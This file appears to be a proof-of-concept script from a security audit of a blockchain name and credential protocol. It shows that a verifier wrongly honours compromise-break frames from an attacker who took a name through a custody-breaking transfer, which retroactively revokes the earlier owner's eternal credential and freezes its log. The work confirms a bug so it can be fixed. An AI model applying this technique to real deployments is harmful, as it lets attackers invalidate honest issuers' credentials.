#!/usr/bin/env python3
"""
PoC 04 — Class I (HIGH): Retroactive `0x0b` Compromise Break & `0x14` Log Freeze After Custody-Breaking Transfer (F-04 / H2-02)

Spec Citation:
  - spec/SPEC-05-contracts-and-credentials.md:105 — `0x0b` compromise breaks MUST be evaluated
    strictly "along the registration's continuous writer-verified history (`SPEC-02 §3.3 SL-LDGR-007`)".
  - spec/SPEC-02-ledger-and-names.md:153 — Custody continuity breaks on any non-owner-authored
    transfer (`SIGHASH != 0x01` or `unsupported_script`).
Code Citation:
  - tools/seallink_verifier.py:3302-3350 (`resolve_name`) & 3686-3721 (`_scan_confirmed_0x0b_breaks`)
    check ONLY local `cls["owner_authored"]` on the `0x0b` self-update (`P2 -> P2`), NEVER checking
    cumulative `custody_broken` across earlier `updates[1..idx]`!

Exploit:
  1. Honest issuer `P1` (`id/issuer`) issues an `eternal` credential anchored at `h = 749100` AND
     confirms a `0x14` transparency log checkpoint (`seq = 1`) at `h = 749100`.
  2. At `h = 749500`, a **custody-breaking** non-`SIGHASH_ALL` transfer (`0x82`) moves `id/issuer`
     from `P1` to attacker `P2`.
  3. At `h = 749600`, attacker `P2` performs a `SIGHASH_ALL` self-update `P2 -> P2` carrying:
       - `0x0b(role="cred", h_c=749000)` targeting `P1`'s historical `link.cred` policy; AND
       - in a second test, `0x0b(role="log_seal", h_c=749000)` targeting `P1`'s `0x14` log!
  4. Unmodified `Tier1Verifier` (strict Draft 2020-12 JSON Schema validation enabled) honors `P2`'s
     post-custody-break `0x0b` frames and retroactively kills `P1`'s pre-transfer eternal credential
     (`CRED_ISSUER_CLOSED`) AND freezes `P1`'s pre-transfer `0x14` log (`CRED_ISSUER_CLOSED`)!

Negative Control:
  - Without `P2`'s `0x0b` frame (keeping the exact same custody-breaking transfer at `h = 749500`),
    BOTH `P1`'s pre-transfer eternal credential AND `P1`'s pre-transfer `0x14` log verify cleanly
    as `ADMIT`!
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc04:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc04:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(genesis: str, tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [{"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True}],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_in(ch: dict[str, Any], ptx: str | None = None, pv: int = 0, ki: dict[str, Any] | None = None) -> dict[str, Any]:
    fk = ki or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx or ch["_fund_txid"], pv, sighash=0x01, witness_extra=[fk["pk33"]], prevout_script_pubkey_hex=fk["p2wpkh_spk"]
    )


def _sign_bip340(payload: dict[str, Any], sk: bytes, xonly: str) -> dict[str, Any]:
    pol = {"m": 1, "pks": [xonly]}
    sig = sl.schnorr_sign(sl.signing_digest(payload), sk, b"\x00" * 32)
    return {"payload": payload, "signatures": {"policy": pol, "sigs": [{"pk": xonly, "sig": sig}]}}


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    genesis = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
    v = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=genesis,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    k_p1, k_p1_cred = _kp("p1-owner"), _kp("p1-cred-role")
    k_p2, k_subj, k_log_seal, k_log_next = _kp("p2-hijacker"), _kp("subj"), _kp("log-seal"), _kp("log-next")

    reg = {"txid": _h32("reg-issuer"), "vout": 0}
    cred_rpol = {"m": 1, "pks": [k_p1_cred["xonly"]]}
    p1_val = {"link": {"cred": k_p1_cred["xonly"]}}

    # Build base chain with honest P1 registration (h=748000), honest P1 update (h=749000),
    # and custody-breaking non-SIGHASH_ALL (0x82) transfer P1 -> P2 at h=749500!
    base_ch = _make_chain(genesis)
    base_rec = sv.make_name_history("id/issuer", reg, k_p1["owner_pol"], p1_val, first_height=748000, update_height=749000)
    u_prev = base_rec["updates"][-1]

    tx_xfer = _h32("tx-custody-break-xfer")
    p2_spk_b, _ = sl.compile_script_policy(k_p2["owner_pol"])
    xfer_out_spk = sl.encode_name_output("NAME_UPDATE", p2_spk_b, name=b"id/issuer", value=b"").hex()
    base_rec["updates"].append({
        "confirmed_height": 749500,
        "op": "NAME_UPDATE",
        "output_script_hex": xfer_out_spk,
        "owner_policy": k_p2["owner_pol"],
        "prev_input": {
            "sighash_bytes": [0x82],  # non-SIGHASH_ALL -> BREAKS CUSTODY CONTINUITY!
            "txid": u_prev["txid"],
            "vout": u_prev["vout"],
            "witness_policy": k_p1["owner_pol"],
        },
        "txid": tx_xfer,
        "vout": 0,
    })
    for u in base_rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = base_ch["block_times"][str(u["confirmed_height"])]
    base_ch["names"]["id/issuer"] = base_rec

    # 1. Honest eternal credential issued by P1 at h=749100 (STRICTLY BEFORE the custody break!)
    cred_payload = {
        "claims": {"verified": True},
        "credential_kind": "subject-claim",
        "genesis": genesis,
        "issued_at": 1769900000,
        "issuer": {
            "name": "id/issuer",
            "owner_policy": k_p1["owner_pol"],
            "registration": reg,
            "role_policy": cred_rpol,
        },
        "lifecycle": "eternal",
        "network": "main",
        "not_before_height": 749000,
        "subject": {"key": k_subj["xonly"], "mode": "key"},
        "type": "seallink-credential/1",
    }
    cred_env = _sign_bip340(cred_payload, k_p1_cred["sk"], k_p1_cred["xonly"])
    cred_txid = _h32("cred-anchor-0x09")
    base_ch["txs"][cred_txid] = {
        "block_hash": _bh(749100),
        "block_time": base_ch["block_times"]["749100"],
        "confirmed_height": 749100,
        "inputs": [_w_in(base_ch)],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x09, sl.content_addr(cred_env)).hex(), "value_sat": 0}},
    }

    # 2. Honest 0x14 transparency log checkpoint (seq=1) confirmed by P1 at h=749100 (BEFORE custody break!)
    gen_seal_tx = _h32("log-gen-seal-tx")
    base_ch["txs"][gen_seal_tx] = {
        "block_hash": _bh(749050),
        "block_time": base_ch["block_times"]["749050"],
        "confirmed_height": 749050,
        "inputs": [_w_in(base_ch)],
        "outputs": {"0": {"script_pubkey_hex": k_log_seal["p2wpkh_spk"], "value_sat": 1000}},
    }
    gen_op = {"txid": gen_seal_tx, "vout": 0}
    log_id = sl.compute_log_id("main", genesis, "cred", "id/issuer", reg, gen_op)
    cp1_payload = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": genesis,
        "genesis_seal_outpoint": gen_op,
        "issuer": {
            "name": "id/issuer",
            "owner_policy": k_p1["owner_pol"],
            "registration": reg,
            "role_policy": cred_rpol,
        },
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_log_next["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op,
        "role": "cred",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1_env = _sign_bip340(cp1_payload, k_p1_cred["sk"], k_p1_cred["xonly"])
    cp1_txid = _h32("cp1-0x14-tx")
    base_ch["txs"][gen_seal_tx]["outputs"]["0"]["spent_by_txid"] = cp1_txid
    base_ch["txs"][cp1_txid] = {
        "block_hash": _bh(749100),
        "block_time": base_ch["block_times"]["749100"],
        "confirmed_height": 749100,
        "inputs": [_w_in(base_ch, gen_seal_tx, 0, k_log_seal)],
        "outputs": {
            "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex(), "value_sat": 0},
            "1": {"script_pubkey_hex": k_log_next["p2wpkh_spk"], "value_sat": 1000},
        },
    }

    # NEGATIVE CONTROL: Without post-custody-break 0x0b, P1's pre-transfer eternal cred & 0x14 log BOTH ADMIT!
    res_cred_ctrl = v.verify_credential(cred_env, cred_txid, _clean_ch(base_ch))
    assert res_cred_ctrl.verdict == "ADMIT", f"Control eternal cred failed: {res_cred_ctrl}"
    res_cp_ctrl = v.verify_log_checkpoint(cp1_env, cp1_txid, _clean_ch(base_ch))
    assert res_cp_ctrl.verdict == "ADMIT", f"Control 0x14 checkpoint failed: {res_cp_ctrl}"

    # POSITIVE EXPLOIT (A): Attacker P2 adds a SIGHASH_ALL self-update P2 -> P2 carrying 0x0b(role="cred", h_c=749000)
    # retroactively revoking P1's pre-transfer eternal credential!
    ch_exp_cred = copy.deepcopy(base_ch)
    brk_cred_obj = {
        "compromised_policy": cred_rpol,
        "genesis": genesis,
        "h_c": 749000,
        "issuer": {"name": "id/issuer", "registration": reg},
        "name_input": {"txid": tx_xfer, "vout": 0},
        "role": "cred",
        "type": "seallink-credential-break/1",
    }
    op0b_cred = sl.encode_opreturn(0x0b, sl.signing_digest(brk_cred_obj).hex(), h_c=749000).hex()
    tx_brk_cred = _h32("tx-p2-0x0b-cred")
    ch_exp_cred["names"]["id/issuer"]["updates"].append({
        "confirmed_height": 749600,
        "block_hash": _bh(749600),
        "block_time": ch_exp_cred["block_times"]["749600"],
        "op": "NAME_UPDATE",
        "opreturns": [{"script_pubkey_hex": op0b_cred, "value_sat": 0}],
        "output_script_hex": xfer_out_spk,
        "owner_policy": k_p2["owner_pol"],
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": tx_xfer,
            "vout": 0,
            "witness_policy": k_p2["owner_pol"],
        },
        "txid": tx_brk_cred,
        "vout": 0,
    })
    res_cred_exp = v.verify_credential(cred_env, cred_txid, _clean_ch(ch_exp_cred))
    assert res_cred_exp.verdict == "REFUSE" and res_cred_exp.refusal_code == "CRED_ISSUER_CLOSED", (
        f"Expected custody-broken 0x0b(cred) to kill P1's eternal credential, got {res_cred_exp}"
    )

    # POSITIVE EXPLOIT (B): Attacker P2 adds a SIGHASH_ALL self-update P2 -> P2 carrying 0x0b(role="log_seal", h_c=749000)
    # retroactively freezing P1's pre-transfer 0x14 transparency log!
    ch_exp_log = copy.deepcopy(base_ch)
    brk_log_obj = {
        "genesis": genesis,
        "h_c": 749000,
        "issuer": {"name": "id/issuer", "registration": reg},
        "name_input": {"txid": tx_xfer, "vout": 0},
        "role": "log_seal",
        "type": "seallink-credential-break/1",
    }
    op0b_log = sl.encode_opreturn(0x0b, sl.signing_digest(brk_log_obj).hex(), h_c=749000).hex()
    tx_brk_log = _h32("tx-p2-0x0b-log")
    ch_exp_log["names"]["id/issuer"]["updates"].append({
        "confirmed_height": 749600,
        "block_hash": _bh(749600),
        "block_time": ch_exp_log["block_times"]["749600"],
        "op": "NAME_UPDATE",
        "opreturns": [{"script_pubkey_hex": op0b_log, "value_sat": 0}],
        "output_script_hex": xfer_out_spk,
        "owner_policy": k_p2["owner_pol"],
        "prev_input": {
            "sighash_bytes": [0x01],
            "txid": tx_xfer,
            "vout": 0,
            "witness_policy": k_p2["owner_pol"],
        },
        "txid": tx_brk_log,
        "vout": 0,
    })
    res_cp_exp = v.verify_log_checkpoint(cp1_env, cp1_txid, _clean_ch(ch_exp_log))
    assert res_cp_exp.verdict == "REFUSE" and res_cp_exp.refusal_code == "CRED_ISSUER_CLOSED", (
        f"Expected custody-broken 0x0b(log_seal) to freeze P1's 0x14 log, got {res_cp_exp}"
    )

    print("[PASS] PoC 04 (F-04 / H2-02): CONFIRMED Class I exploit — post-custody-break attacker P2")
    print("       retroactively killed P1's historical eternal credential AND froze P1's 0x14 log via 0x0b!")
    print(f"       Exploit A (eternal cred): {res_cred_exp.verdict}/{res_cred_exp.refusal_code} | Control: {res_cred_ctrl.verdict}")
    print(f"       Exploit B (0x14 log):     {res_cp_exp.verdict}/{res_cp_exp.refusal_code} | Control: {res_cp_ctrl.verdict}")


if __name__ == "__main__":
    main()
